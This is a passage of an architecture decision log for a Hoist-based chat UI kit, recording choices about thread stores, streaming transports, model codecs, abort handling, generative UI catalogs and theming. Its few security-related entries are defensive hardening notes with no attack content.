**Status.** Accepted.

**Decision.** `ChatThreadStore` is an adapter the app implements against its backend: list,
load, rename and delete threads. `ChatThreadsModel` holds one `ChatModel` per open thread, so a
turn keeps running in the background while the user reads another thread. `chatThreadList`
renders the list. The concurrency rules one app's tests pin down become the model's spec.

**Why.** All three apps built a thread sidebar by hand, each with the same race bugs to avoid. A
store adapter keeps the kit out of each backend's storage format.

## D21. A workspace shell

**Status.** Accepted.

**Decision.** `chatWorkspace` lays out a thread sidebar, the conversation and an optional side
panel, on Hoist `PanelModel`, sized to its parent.

**Why.** One app's largest cost was working around a third-party chat shell: CSS overrides, DOM
observers and a rebuilt composer. Another built the same layout on Hoist `Panel` by hand.

## D22. Generative UI binds data by reference, through four delivery modes

**Status.** Amended by [D121](#d121-reply-text-reaches-the-catalog-through-ui-formats): component
tags in markdown are one text format of several, and a delivery mode can name any format. Amended
by [D148](#d148-one-rule-plans-every-load-by-reference): a component loads the rows it shows by one rule, not by page.

**Decision.** One catalog, delivered four ways: display tools that the server answers, client
tools (built), component tags in markdown, and a UI document in the text stream. A `ref` prop
names an artifact, such as a result set from a tool. The kit resolves it through an artifact
registry and an app-supplied `ChatDataSource` that fetches by page. The catalog exports its tool
schemas, prompt and a version hash, so a server agent can register it. Updates D15.

**Why.** In both apps that use generative UI, the model writes a view over data that a server tool
produced, and the client fetches and formats the rows. That keeps large data out of the token
stream and keeps numbers exact. A server-run loop also cannot take client tools.

## D23. An activity timeline, and one tool display setting

**Status.** Amended by [D92](#d92-the-showcase-features-what-stays).

**Decision.** Agentic replies show their tool calls, reasoning and narration in one collapsible
timeline, with nested sub-agents. `ChatToolSpec.display` becomes one enum: `card`, `inline`,
`timeline`, `answer`, `pinned` or `hidden`.

**Why.** An agent that makes twenty calls per reply cannot show twenty cards, and both data apps
built a timeline by hand.

## D24. Bring your own LLM

**Status.** Accepted.

**Decision.** A kit `ChatService` resolves a default transport from server config, so a helper
agent needs no wiring of its own. A `ChatCompletionsCodec` covers OpenAI-compatible gateways.
`ChatService` is withdrawn by [D81](#d81-chatservice-leaves-the-kit). The codec stays.

**Why.** Enterprises choose their own model and gateway, and most gateways speak the OpenAI chat
completions format. The codec and transport split (D5) is the seam that makes this cheap.

## D25. The hoist-core streaming companion belongs to hoist-core

**Status.** Accepted.

**Decision.** The kit does not build `renderSSE()`, a streaming `renderNDJSON()` or a streaming
proxy mode. It keeps the documented relay controller in the transport README and in Toolbox, and
the report specifies what hoist-core should add.

**Why.** It is hoist-core code, owned by the hoist-core team.

**Upstream.** Filed as [xh/hoist-core#618](https://github.com/xh/hoist-core/issues/618).

## D26. Snapshots now, a beta tag when the v1.0 API settles

**Status.** Superseded. The kit went from snapshots straight to the 1.0.0 release, with no beta.
`docs/build-and-publish.md` covers releases.

**Decision.** The kit keeps publishing `-SNAPSHOT` builds under `next`. The first tagged
pre-release (`1.0.0-beta.1`) follows when the server-mode API settles.

**Why.** A tag earlier than that would promise a stability that the server-mode work is about to
break.

## D27. The Hoist floor is 89.0.0

**Status.** Accepted.

**Decision.** The kit requires `@xh/hoist` 89.0.0 or later. Apps on 88 upgrade first.

**Why.** Hoist 89 is the first release with the unit test kit the kit's tests use, and it is now
released.

## D28. No Python reference agent in v1.0

**Status.** Accepted.

**Decision.** The kit publishes its event contract (AG-UI plus `xh.chat.*`) and recorded streams
for conformance tests. It does not ship a Python reference agent.

**Why.** Agent services use many frameworks. A contract and recorded streams serve all of them,
and a service team can run them in its own CI.

## D29. AG-UI interrupts first for server-side human-in-the-loop

**Status.** Amended by [D86](#d86-interrupts-use-standard-ag-ui-only).

**Decision.** A server agent asks the user a question through the AG-UI interrupt outcome, and the
kit resumes the run with a structured answer. Where an agent cannot emit AG-UI interrupts, it
sends an `xh.chat.interrupt` custom event.

**Why.** AG-UI 1.0 standardizes the interrupt outcome and resume entries. A fallback keeps agents
on older adapters working.

Amended by [D86](#d86-interrupts-use-standard-ag-ui-only): the `xh.chat.interrupt` fallback is
dropped.

## D30. Backend tool errors travel in the result's metadata

**Status.** Accepted.

**Decision.** A `TOOL_CALL_RESULT` with `metadata.error` (the error text), or with
`metadata.isError: true` (the text as `content`), fails its call as `output-error`. An
`xh.chat.toolError` custom event does the same, for a backend that cannot set `metadata`.
`AnthropicCodec` maps a server tool result block that reports an error to the same failure.

**Why.** AG-UI's result event has no error field, so a failed backend tool showed as a success.
AG-UI's tool message has `error`, and `metadata.error` mirrors it. A custom event covers servers
on strict AG-UI libraries.

## D31. An error boundary around each message and each part

**Status.** Accepted.

**Decision.** Each message, and each part within it, renders inside Hoist's `ErrorBoundary`. A
part that throws shows a compact note with a Details disclosure, and Hoist's exception handler
logs the error with no alert. A streaming part gets another try when its state changes, and a
data part when it is replaced.

**Why.** Renderers are app code and model-driven content, and one that throws took down the whole
list. Hoist's boundary keeps Hoist's logging. The retry on a state change lets a renderer that
throws on partial input recover, without a re-render on every flush.

## D32. The catalog refuses schema keywords it cannot check

**Status.** Accepted.

**Decision.** The `ChatUiCatalog` constructor throws on any props schema keyword that affects
validity and that the checker does not implement, such as `$ref`, `allOf` or
`exclusiveMinimum`. It also compiles each `pattern`, and throws on one that does not compile.

**Why.** The catalog promises that the model passes only schema-valid props. A keyword the checker
skipped broke that promise unseen.

**Alternatives.** A full JSON Schema validator. It adds a dependency. Ajv, a common choice,
compiles each schema to code with `new Function`, which a strict content security policy
forbids.

## D33. File chips follow the markdown image policy

**Status.** Accepted.

**Decision.** `ChatFileChip` loads an image at a URL only if `allowImages` permits it. An image
with inline `data` always shows.

**Why.** A backend file part with an image URL reopened the data leak that D16 closed. Inline data
loads nothing, so the user's own attachments need no policy.

## D34. A silent stream fails as a turn error, coded `stalled`

**Status.** Amended by [D64](#d64-a-failure-shows-inline-and-the-next-action-sits-above-the-composer).

**Decision.** The HTTP transports take an `idleTimeout`. Any data resets it, including an SSE
comment or an `{"type": "xh.heartbeat"}` NDJSON record, which is never decoded. When it fires, the
transport closes the connection and yields `RUN_ERROR` with code `stalled`.

**Why.** Hoist's `timeout` covers only the wait for the response to start. A `RUN_ERROR` keeps the
stall in the conversation, with Retry, rather than an exception report. A heartbeat record lets an
NDJSON server keep a slow tool call alive without inventing an AG-UI event.

## D35. A send blocker returns the reason to wait

**Status.** Accepted.

**Decision.** `ChatModelConfig.sendBlocker` returns why the user must wait, or null. The chat
reads it as a computed value. While it returns a reason, `canSend` is false, `sendAsync`,
`editMessageAsync`, `retryAsync` and `regenerateAsync` do nothing, and the composer disables Send
with the reason as its tooltip and as an accessible status. Resuming a paused turn (approve, deny,
or an interactive tool's answer) is not blocked, because it finishes a turn already under way.

**Why.** A reason, not a boolean, tells the user what to do next. Blocking `sendAsync` too keeps
suggestion chips and card actions from getting around the rule.

## D36. Inline calls show nothing until approved

**Status.** Accepted.

**Decision.** An inline tool call renders no output while it waits for approval, unless its tool
sets `approvalPreview`. A denied call renders none.

**Why.** An inline call's output is the UI the user is asked to allow. Showing it before approval,
or after a denial, shows what the user has not agreed to.

## D37. A turn aborts with a `ChatAbortError` that names its reason

**Status.** Accepted.

**Decision.** `ChatModel` aborts a turn's signal with a `ChatAbortError`, whose `reason` is a
`ChatAbortReason`: `stop`, `detach`, `clear`, `load` or `destroy`. Its `name` is `AbortError`.

**Why.** Section 2.4 of the server-mode spec passes the reason itself as the signal's `reason`.
But `signal.throwIfAborted()` and `fetch()` throw the reason as is. A bare string would then reach
Hoist's `FetchService`, which tells an abort from a network failure by the name `AbortError`, and
the kit's own abort checks. An error with that name keeps every abort an abort, and still says
why.

## D38. Only a stop cancels, and only a step in flight

**Status.** Accepted.

**Decision.** `stop()` calls `ChatTransport.cancelAsync()` only while a step is in flight. It
passes a `ChatRunRef`: the thread id, the run id from `RUN_STARTED` (or else the step's own id),
the turn id, and the step's request. In server mode, a `detach()`, `clear()` or
`loadMessages()` with a step in flight marks the reply `metadata.detached`. A stop while a client
tool runs, or while the turn waits for the user, sends no cancel.

**Why.** Between steps no run is going on the server, so a cancel has nothing to stop, and a
detached flag would claim an answer the server is not writing. The request rides on the run ref
so that `HttpChatTransport.cancelUrl` can send the `headers` and `params` of the stopped step,
which the app builds from a request.

**Alternatives.** A separate header option for the cancel call. It duplicates `headers` for
every app that authenticates with an agent server.

## D39. A new thread's id may change once, on its first run

**Status.** Amended by [D55](#d55-fixes-from-review-5-of-server-mode).

**Decision.** In server mode, a thread id is provisional until the first `RUN_STARTED` of the
thread. If that event reports another id, the chat adopts it. A thread starts with the
constructor, `clear()`, or `loadMessages()` with no thread id. A thread id given with history,
through `initialMessages` or `loadMessages()`, is the backend's and never changes.

**Why.** It covers both kinds of backend: one that takes the id the browser mints, and one that
mints its own on the first turn. Adopting only once keeps a misbehaving agent from moving a
thread that the thread layer has already keyed.

Amended by [D55](#d55-fixes-from-review-5-of-server-mode): history means messages with a user
message. A greeting alone leaves the id provisional.

## D40. `AnthropicCodec` is a client-mode codec

**Status.** Accepted.

**Decision.** `AnthropicCodec.encodeRequest()` throws for a request with `historyMode: 'server'`.

**Why.** The Messages API keeps no state, so each request must carry the whole history. A
server-owned conversation sends only the new message, which the API cannot answer. The codec
cannot know the mode when it is built, so it throws on first use, with a message that names the
mode.

## D41. The text transform sees the raw text

**Status.** Accepted.

**Decision.** The reducer keeps the raw text of each text part of a step, and passes all of it to
`textTransform` on each change. It stores the result. A turn that ends before its stream does
still gets a final call, with `isStreaming: false`.

**Why.** Suppose a transform ran on its own earlier output plus each new delta. It would see a
tag split across deltas in pieces, such as `<thin` and `king>`, and could never strip it. Running on the
raw text makes any pure transform correct, at the cost of one call per batch per changed part.

## D42. Small additions to the server-mode spec

**Status.** Accepted.

**Decision.** WP 1 adds these to the server-mode spec:

- `ChatModel.detach()`, a public way to abort with `detach`. The thread layer and apps need it to
  leave a turn running on the server.
- A turn that ends with `aborted` tracks as `Turn stopped`, beside `Turn complete` and `Turn
  failed`, so stopped turns stay visible in activity tracking. Each track also sets Hoist's own
  `elapsed`.
- `ChatModel.setFeedbackSubmitter()` and `canSubmitFeedback`, the seam through which
  `ChatThreadsModel` supplies its store's submitter to a chat the app built.
- `ChatModel.threadId` is a getter over a private observable, so only the chat sets it.
- `hasOlderMessages` is `@bindable`, so the thread layer sets it without an action of its own.
- `runOptions` is `@bindableRef`, and each send takes a deep copy. A deep observable would put a
  MobX proxy in message metadata.
- A retry, regenerate or edit re-runs with the run options recorded on its user message.
- `ScriptedRequestContext.stepIndex` stays, read from the request, because Toolbox demos use it.

**Why.** Each fills a gap the spec leaves open, without changing its contract.

## D43. The thread layer reaches a chat through three seams

**Status.** Accepted.

**Decision.** `ChatModel` gains `setThreadCreator()` and `addSendBlocker()`, beside
`setFeedbackSubmitter()` (D42). The chat awaits its thread creator before the first request of a
new thread, in either history mode, and adopts the id it returns as it would one from
`RUN_STARTED`. A failed create fails the turn, with Retry. An added blocker holds back sends as the
configured `sendBlocker` does, and is checked after it. `ChatThreadsModel` shares one
`createThreadAsync` call per local id, and drops it only if it failed.

**Why.** Section 3.3 rule 5 needs the create awaited before the first run, but the app builds the
chat and its transport, so the thread layer cannot wrap either. The thread layer also needs to
block sends while history loads, after a failed load, and while another thread runs, on chats
that may have a `sendBlocker` of their own.

**Alternatives.** Create the thread when the user starts it. That would leave an empty row on the
backend for every New chat click.

## D44. A run that finishes with nothing fails, coded `empty-response`

**Status.** Amended by [D64](#d64-a-failure-shows-inline-and-the-next-action-sits-above-the-composer).

**Decision.** The stream reducer fails a reply that has no parts when its run finishes. The turn
ends as an error, with Retry, in both history modes.

**Why.** Section 3.3 rule 9. Each chat guards its own turn, so the rule belongs in the chat, not
in the thread layer. A blank reply looked like a success and gave the user nothing to retry.

## D45. The thread list is a computed overlay

**Status.** Accepted.

**Decision.** `ChatThreadsModel.threads` is a computed value, not the `@observableRef` field of
section 3.2. It joins the threads started here that the store has not listed yet, and the store's
own pages, then lays pending renames, pins and deletes over them by id. An edit stays laid over
the list until a list requested after its store call ended applies. A failed edit leaves the
overlay at once, which is the whole rollback. A list applies only if no newer list has, by a
request count of the model's own rather than `loadSpec.isStale`, so that further pages check the
same count.

**Why.** Rule 1, and the stale list that brought a deleted thread back in assistant-ui (#8194). A
list sent before a delete ended can still arrive after it. An overlay that outlives the store call
by one list covers that case, and a newer rename survives an older one that fails.

## D46. Small additions to the thread layer spec

**Status.** Accepted.

**Decision.** WP 2 adds these to the thread layer spec:

- `reloadThreadAsync()`, the Retry of rule 8. It also catches up on a turn that the backend
  finished on its own. `loadError` holds the selected thread's failure, and `listError` the last
  list failure, shown inline rather than as a toast.
- `selectedSummary`, `hasMoreThreads`, and `olderMessagesTask` beside `listTask` and `loadTask`,
  so that a list can show "loading older" without masking the conversation.
- `ChatSeedSpec` is `{draft, runOptions}`. Seed messages are left out, as a server-owned thread
  would lose them on reload.
- A chat that changes its thread id while busy has adopted the backend's id, and the model
  re-keys the thread. One that changes it while idle, through `clear()` or `loadMessages()`, holds
  a new thread, and the old thread stays in the list.
- A closed chat's draft and run options are kept by thread id, and restored when it opens again.
- Deleting threads stops any turn running in them. Deleting the selected thread selects a new one.
- A missing thread is a store error with `httpStatus` 404, as Hoist's `FetchService` reports it,
  or an empty page.
- A refresh asks for as many threads as the list holds, so loaded pages stay. A turn that ends
  reloads the list after one second, debounced across turns.
- With `allowConcurrentTurns: false`, sends, edits, retries and regenerations wait while another
  thread runs (D35). A paused turn can still resume.

**Why.** Each fills a gap the spec leaves open, without changing its contract.

## D47. Choices in the generative UI core

**Status.** Amended by [D121](#d121-reply-text-reaches-the-catalog-through-ui-formats): the choices
for tag attributes apply to the tag format, one of the catalog's text formats. Amended by
[D137](#d137-an-allow-list-entry-matches-by-origin-and-path-prefix): an allow list entry matches
by origin and path prefix. Amended by
[D147](#d147-generative-ui-formats-values-with-hoists-named-formats): a view has no `units`, and
`applyDataView()` scales no column.

**Decision.** WP 7 step 1 builds the generative UI core, with these choices where the spec is open
or differs from the kit's conventions:

- Components run actions with `context.runActionAsync()`, not `runAction()`, as every method
  that returns a promise takes the `Async` suffix.
- `tools` holds the component tools only. The document tool is `documentTool`, and the
  display-only specs for a server-run loop are `displayTools`. `toPrompt()` and `toToolSchemas()`
  default to the `tools` mode, so a catalog sends what it sent before.
- An element has at most one parent. A child listed under two parents renders twice, and a chain
  of such diamonds grows the render exponentially.
- The catalog reaches a chat's artifacts through its `artifacts` config, a function of the
  `ChatModel`. `ChatModel` does not change, and a later `ChatModelConfig.catalog` can supply the
  chat's own registry.
- A tag attribute for a prop that takes only strings keeps its text as written. For a prop that
  takes no strings, a number, boolean or null parses as JSON. An open tag closed at once, as
  `<ui-x ...></ui-x>`, counts as self-closing, and a backslash escapes a tag.
- `maxInlineRows` defaults to 500, so the built-in chart's 500 points pass. The element and depth
  caps default to 50 and 8.
- `openUrl` allows no URL until the app sets `urlAllowList`, and never one that is not `http` or
  `https`. A `send` action's context is capped at 2,000 characters of JSON.
- `callTool` runs a client tool of the chat, outside the history, and refuses a backend tool.
- `applyDataView()` throws for a view that names an unknown column. Its `totalRows` counts the
  rows that pass the filter, before `top`. A scaled column notes its `units`.
- `fallback` and `placeholder` on the catalog config let the desktop step draw both with Hoist
  components, as `genui` is platform-neutral.
- The card allows `send` actions only, unless its `actionTypes` option allows more.

**Why.** Each keeps the spec's contract, follows a kit convention, or closes a gap the spec leaves
open.

## D48. Only the latest reply with changes can be undone

**Status.** Superseded by [D92](#d92-the-showcase-features-what-stays).

**Decision.** `ChatModel.undoableMessageId` names the latest reply that holds undo functions, once
its turn ends, and only while no turn runs or waits for the user. `undoTurnAsync()` runs that
reply's undo functions, newest first. Once it is undone, the reply before it with changes becomes
undoable. If an undo function throws, the undo stops, a toast reports it, and the rest stay for
another try. A retry, regenerate, edit, clear or load drops the undo functions of the replies it
discards. An undo of a tool that finishes after a stop is still kept.

**Why.** The helper plan keys undo by reply but does not say which replies may undo. The tool groups
build each undo from a snapshot of persistable state, so undoing an older reply would also revert
every later one. One undoable reply at a time keeps undo exact.

**Alternatives.** An Undo action on every reply with changes. It would silently revert later
replies.

## D49. Choices in the helper agent core seams and `ChatCompletionsCodec`

**Status.** Superseded in part by [D52](#d52-a-codec-sends-one-run_finished-per-step).

**Decision.** WP 9 steps 1 and 2 add these to the helper plan:

- A context provider's `getContext` may return null, to send nothing for a step. A provider that
  throws fails the turn, with Retry. The chat skips the provider pass entirely when it has none,
  so a chat without providers starts each step as before.
- `AgUiCodec` sends a provider's description, or else its name, as the AG-UI `description`, and a
  string value as is. `AnthropicCodec` and `ChatCompletionsCodec` send each provider as a
  `<context name="...">` section. Placed in the system prompt at first, and moved after the
  history by [D55](#d55-fixes-from-review-5-of-server-mode).
- `ChatToolSpec.preview` is `boolean | (input) => ReactNode`. True replaces `approvalPreview`,
  which stays as an alias because the generative UI docs still name it, and another work package
  owns them.
- The desktop message view shows the Undo action, beside Regenerate.
- `ChatCompletionsCodec` finishes each step on the chunk with a `finish_reason`, because the
  `[DONE]` sentinel never reaches a codec. The usage chunk that follows becomes a second
  `RUN_FINISHED` with only `usage`, which the reducer already merges into the reply. Superseded by
  [D52](#d52-a-codec-sends-one-run_finished-per-step).
- It decodes `refusal` as text, and `reasoning_content`, which some gateways add, as reasoning. It
  sends no reasoning back, and prefixes a failed call's result with `Error:`, as the format has no
  error flag.

**Why.** Each fills a gap the spec leaves open, without changing its contract.

## D50. `ChatService` reads `chatConfig`, and its prompt is static text

**Status.** Withdrawn by [D81](#d81-chatservice-leaves-the-kit).

**Decision.** The soft config is `chatConfig`, not `xhChatConfig`. `createTransport({system})`
takes the prompt as a string. An AG-UI backend gets it as a `context` entry.

**Why.** hoist-core reserves the `xh` prefix for its own configs, and asks apps to avoid it. The
app creates this config, so it follows the naming rule for app configs. A static prompt caches.
Live state goes through context providers, which work with every codec. `AgUiCodec` also builds
its context synchronously, so it could not await a prompt function.

## D51. Choices in the tool groups

**Status.** Withdrawn by [D80](#d80-component-helpers-leave-the-kit-for-v1).

**Decision.** WP 9 step 3 adds these to the helper plan:

- A group is a `ChatToolGroup` of `{tools, contextProvider, prompt, suggestions}`. Each tool's
  `parameters` is a getter, so its enums follow the model on every step with no change to
  `ChatToolSpec`.
- There is no list tool. The context provider sends the current columns or widgets on every step,
  and the dashboard prompt lists the widget types the model may add.
- The model can change a dashboard widget's settings only through a `settingsSchema` the app
  supplies per view spec. The tools check the keys, and leave the values to the widget.
- `gridTools` restores only the part of the grid a tool changed. `dashCanvasTools` restores the
  dashboard's persistable state, as the spec says.
- `move_widget` changes one widget's layout through `DashCanvasModel.onRglLayoutChange()`, the one
  public setter for a layout that keeps view ids. `loadState()` regenerates ids by position.
- `set_dashboard` does not ask first, as the Toolbox agent's equivalent did not. It is undoable.
  `clear_dashboard`, `reset_dashboard`, `reset_view`, `save_view` over the current view, and
  `open_view` with unsaved changes ask first.
- `save_view` waits 500 ms before it saves. A persistence provider debounces its writes by 250 ms
  by default, so the wait lets changes from earlier in the turn reach the view manager. Saves have
  no undo.

**Why.** Each keeps the spec's contract, or follows the Hoist API where the spec is silent.

## D52. A codec sends one `RUN_FINISHED` per step

**Status.** Accepted.

**Decision.** `ChatCompletionsCodec` holds its `RUN_FINISHED` back until the usage chunk, or the
end of the stream, and sends one event with the usage. A `ChatDecoder` may add a `flush()`, which
the HTTP transports call after the last record of a stream that ended normally. The codec holds
the finish only with `includeUsage`, so a stream that asks for no usage finishes at once. This
replaces the second `RUN_FINISHED` of D49.

**Why.** AG-UI ends a run with one `RUN_FINISHED`, and the kit documents it as the last event of a
step. The reducer merged a second one, but any other reader of the stream, such as a relay or a
test, saw two finishes.

**Alternatives.** Wait for the usage chunk with no flush. A gateway that ignores `stream_options`
would then never finish, and every turn would fail as `incomplete-stream`.

## D53. `preview` replaces `approvalPreview`

**Status.** Superseded. The alias is removed.

**Decision.** `ChatToolSpec.approvalPreview` is deprecated. It still works, and `ChatModel` logs a
deprecation warning once for a tool that sets it. The generative UI docs name `preview: true`.

**Why.** `preview: true` does all that `approvalPreview` did, and `preview` also takes a function
of the input for a tool that renders no output of its own. Two options for one behavior split the
docs and the specs. D49 kept the alias only because another work package owned the docs.

**Alternatives.** Remove the alias at once. The kit has no release yet, but apps already build on
its snapshots, so a warning gives them a release to move.

## D54. Choices in the generative UI wiring of `ChatModel`

**Status.** Accepted.

**Decision.** WP 7 step 1 wires a catalog into `ChatModel`, with these choices:

- The catalog's `modes` select its tools. A client-mode chat sends the component tools for
  `tools`, and the document tool for `document`. A server-mode chat adds the display tools for
  every mode. The modes also become the default of `toPrompt()` and `toToolSchemas()`, so the
  prompt and the tools agree.
- A catalog tool the app also lists in `tools`, as the same object, is added once. One that
  shares only its name with an app tool throws.
- Every chat has an artifact registry, with or without a catalog. A catalog with no `artifacts`
  config reads the chat's registry.
- `catalogVersion` is a field of `ChatRunRequest`, not a key in `runOptions`. `AgUiCodec` sends
  it in `forwardedProps` in server mode, beside the turn's ids. `runOptions` stays the user's
  choices, copied onto the user message. A retry then sends the current version, not the one of
  the first send.
- A reply records `metadata.catalogVersion` when its turn ends, if it calls a catalog tool, holds
  an `xh.chat.ui` data part, or has a component tag in its text. A document with no version of its
  own takes the version of its message, read untracked. A live reply uses the current catalog, so
  its renderers need not re-render when the version lands.
- A chat with a catalog renders `xh.chat.ui` data parts with no extra config. App data renderers
  take precedence.
- `AgUiCodec` sends the context of the turn's user message as a `context` entry, on each step of
  the turn. Earlier messages' context is not sent: a server-mode backend has seen it, and AG-UI
  has no field for it on a message. `AnthropicCodec` and `ChatCompletionsCodec` add a
  `<message-context>` block after the text of each user message with context, so the whole history
  keeps it.
- `ChatModel` has no `callToolAsync()`. A tool call that the model never made is not valid
  history: the model would see a result for a call it did not make. In server mode, the server
  owns the history and the tool loop, and the browser cannot add a call to it. The `callTool`
  action runs a client tool outside the history, as D47 says.

**Why.** Each keeps the contract of the generative UI spec, and closes a gap that the wiring leaves
open.

**Alternatives.** Always send the document tool. Its schema is a union of every component, which
costs tokens on every step of a chat that never nests components.

## D55. Fixes from review 5 of server mode

**Status.** Accepted.

**Decision.** Review 5 of server mode led to these changes:

- A thread id given with `initialMessages` or `loadMessages()` is the backend's only if the
  messages hold a user message. A greeting alone is not history, so a new thread with a greeting
  still calls its thread creator and adopts the id from `RUN_STARTED`. This amends D39.
- The thread layer keeps a chat open while its turn waits for the user, and lists it in
  `awaitingThreadIds`. A closed chat would lose the question, and the store has no record of it.
- A delete of a thread whose create is in flight waits for the create, and deletes the backend's
  id too.
- In server mode, `AgUiCodec` sends only the client tool calls of a `continue` step, with their
  results. The server wrote the rest of the step and ran its own calls.
- `AnthropicCodec` puts live context at the end of the last user turn, after the history's
  breakpoint. `ChatCompletionsCodec` sends it as a last `user` message. In the system prompt, it
  came before the history, so each change voided the cached history. This replaces the placement
  of D49.
- Sends wait while an undo runs, so that a new turn's tools cannot act on what the undo restores.

**Why.** Each fixes a defect the review found. The scratch tests that confirmed them are now specs.

**Alternatives.** For live context, mid-conversation system messages. Not every gateway accepts a
system message after the first.

## D56. Fixes from review 5 of generative UI

**Status.** Amended by [D147](#d147-generative-ui-formats-values-with-hoists-named-formats): a
view has no `units`, so it scales no column. Amended by [D148](#d148-one-rule-plans-every-load-by-reference): a view runs only over a
whole result, and `ChatDataHandle` is gone.

**Decision.** Review 5 of generative UI led to these changes:

- The `context` of a `send` action is a flat object of at most 8 short values, such as record
  ids. The button's tooltip shows it, and the message view shows it under the sent message. The
  codecs send it to the model. This amends D17: the context is no longer hidden, so it cannot
  carry an instruction the user does not see.
- Component, handler, migration, artifact and data renderer names are looked up as own
  properties. A tag such as `<ui-constructor/>` is an unknown component.
- A tag attribute named `__proto__` fails, and every props schema must have `type: 'object'`.
- A catalog call that has a result but fails its props renders the fallback. A server's display
  tool answers before the browser checks, so the inline status cannot report the failure.
- A view applies only to the rows it gets. `ChatDataHandle.isComplete` says when the first page
  holds them all. `units` scales `number` columns, not `integer` ones.
- A stored tag for an older catalog runs through the migrations before it falls back. The parser
  keeps the name and props of a tag for an unknown component, so a migration can rename it.
- The catalog caches each component segment by its tag, so a tag keeps its props object while the
  text after it streams.
- A `callTool` action waits while the chat is busy, and refuses a tool whose schema the catalog
  cannot check fully. It keeps no undo, as the call is not in the history.
- Shared internal helpers live in the top-level `impl/`, so no package reaches into another's.

**Why.** Each fixes a defect the review found, or closes a gap between the code and its docs.

**Alternatives.** For the context, leave it out of the card's default schema. A button that acts
on a record then has to spell the record's id out in its text.

## D57. The kit is usable in layers

**Status.** Accepted.

**Refined** by [D82](#d82-a-narrow-interface-needs-a-second-implementer) and
[D89](#d89-the-kit-is-built-from-swappable-subsystems).

**Decision.** Apps should be able to use the kit at four levels: building blocks alone, the engine
without the kit's UI, the kit's components over the app's own state, and the whole chat. Where a
component or model needs only part of `ChatModel`, it depends on a narrow interface that
`ChatModel` implements, rather than on the class. This is a design goal, weighed against cost, not
a rule that every part must meet.

**Why.** Teams may want one piece, such as the composer or a generative UI grid, without adopting
the whole conversation model. A hard dependency on `ChatModel` forces that adoption. A narrow
interface costs little when the coupling is small, and keeps the full chat working as before.

**Alternatives.** A separate headless package, or a runtime abstraction like those of other chat
kits. Both cost more than the reuse we know of today.

## D58. Design tokens replace the kit's theme variables

**Status.** Amended by D136.

**Decision.** `styles/vars.scss` takes the design's tokens and drops the old names, with no
aliases. The kit is pre-1.0 (D26), so the changelog lists the renames as breaking.

- Every kit variable is `--xh-chat-*`, with no unprefixed hook. An app overrides one on
  `body.xh-app`, as with Hoist's own variables.
- A size or a time carries its unit in the value (`--xh-chat-turn-gap: 24px`). There are no
  unitless values with `-px` or `-ms` twins.
- Names follow Hoist's grammar, `--xh-chat-{element}-{state}-{property}`, with the property
  suffixes Hoist uses (`-bg`, `-text-color`, `-border-color`, `-gap`, `-padding`, `-font-size`).
- Values follow the specs: one 4px radius, a 1,100px column and a 640px prose cap, a 13px body,
  full `--xh-border-color` frames, and no shadows or literal colors.
- `--xh-chat-meta-text-color` is the one dark override, for contrast (A6).
- `.xh-chat--compact` sets the compact values on the variables components read directly, as one
  derived on `body` keeps the value computed there.
- Reads of Hoist's own variables use the names of the installed Hoist, such as `--xh-pad-px`,
  until the kit moves to the Hoist major with the new names. Hoist's codemod then migrates them.

**Why.** hoist-react's `css-var-simplify` branch, due in its next major, drops the unprefixed hooks
and the unitless values with `-px` twins. The kit follows that simpler model from the start, so
it has nothing to migrate when Hoist lands it. The handoff's hooks and twins copied the old Hoist
model.

**Alternatives.** The handoff's hooks and twins. They copy a model Hoist is about to retire.

## D59. Kit-wide settings live in `ChatKit.defaults`

**Status.** Accepted.

**Decision.** `core/ChatKit.ts` exports `ChatKit`, a class with a `static defaults` object, as
`GridModel.defaults` and `FetchService.defaults` are in Hoist. An app sets fields at startup, in
its `AppModel` or `Bootstrap.ts`. A setting that belongs to one component sits in that component's
`defaults`, as with Hoist's `Button.defaults`. Instance config and props always win. Section 3
lists every setting and its home.

**Why.** A library has no app config of its own, and several settings span many components. Hoist's
`static defaults` pattern needs no service install and no server round trip, and Hoist developers
already know it.

**Alternatives.** Fields on `ChatService`. It is optional, it reads the backend config (D50), and a
chat without a backend still needs these settings. A soft config. It suits server-admin settings,
but icons and key bindings are code.

## D60. Reduced motion, with `reducedMotionSpinner`

**Status.** Accepted.

**Decision.** Under `prefers-reduced-motion: reduce`, or inside an `.xh-chat--reduced-motion`
element, each moving cue in chat has a static twin: a solid caret, no shimmer, instant reveals,
and text that lands in whole lines at most 4 times a second. The ticking elapsed time and the
status words still show "busy". `ChatKit.defaults.reducedMotionSpinner` is `'static'` or `'spin'`,
default `'static'`. Static swaps Hoist's `Spinner` for a static hourglass icon inside chat only.
`'spin'` keeps Hoist's spinner.

**Why.** Anselm chose the static spinner (A1). Hoist's spinner ignores reduced motion on purpose,
because Citrix sessions often report it. The flag lets an app on Citrix keep Hoist's behavior.

**Later.** `reducedMotionSpinner: 'spin'` keeps only the spinner moving. An app whose users always
report reduced motion, as over Citrix, now adds `xh-chat--motion` to an ancestor of the chat to
keep every cue moving, while `xh-chat--reduced-motion` on a container still forces the twins.

## D61. The assistant icon and assistant profiles

**Status.** Accepted.

**Decision.** `ChatKit.defaults.assistantIcon` is a function that returns the icon, default
`() => Icon.ai()`. A `ChatAssistantProfile` `{id, name, icon?, description?, status?}` overrides it
for one assistant. A component's `assistantIcon` prop overrides both. The reply header, the
empty state, the helper button and header, the workspace header and the launcher read it in that
order: prop, profile, kit default. A reply names its profile in `metadata.assistantId`, set from a
routing event when the backend sends one.

**Why.** Anselm chose sparkles, never the wand, and made it configurable (A5). The kit already names
the props `assistantName` and `assistantIcon`, and a second word for the same thing would split the
API (R15). A function returns a fresh element for each use.

## D62. A display status over the existing statuses

**Status.** Accepted.

**Decision.** `ChatReplyStatus` is the display vocabulary: `idle`, `submitted`, `streaming`,
`recomposing`, `runningTool`, `paused`, `waitingToRetry`, `detached`, `stalled`, `interrupted`,
`cancelledByServer`, `error` and `aborted`. A pure function in `core/` derives it from a message,
its turn's activity time and the clock. `ChatStatus` and `ChatMessageStatus` do not change. Each
value has one icon, one label and one color in one desktop table.

- `interrupted` and `cancelledByServer` come from `RUN_ERROR` codes `interrupted` and `cancelled`,
  with the server's text as the reason.
- `waitingToRetry` is an error with `retryAfterSeconds` while its countdown runs.
- P6's `stopping` state is left out, as `stop()` takes effect at once (R3).

**Why.** The specs need a richer vocabulary than the model's lifecycle, but most of it is a reading
of state the model already holds. A derived value keeps the model's statuses small, and a pure
function is easy to test against P6's matrix.

**Alternatives.** Add the states to `ChatMessageStatus`. Stored history would then hold clock
states such as `stalled`.

## D63. Stalled is a soft state before D34's hard timeout

**Status.** Accepted.

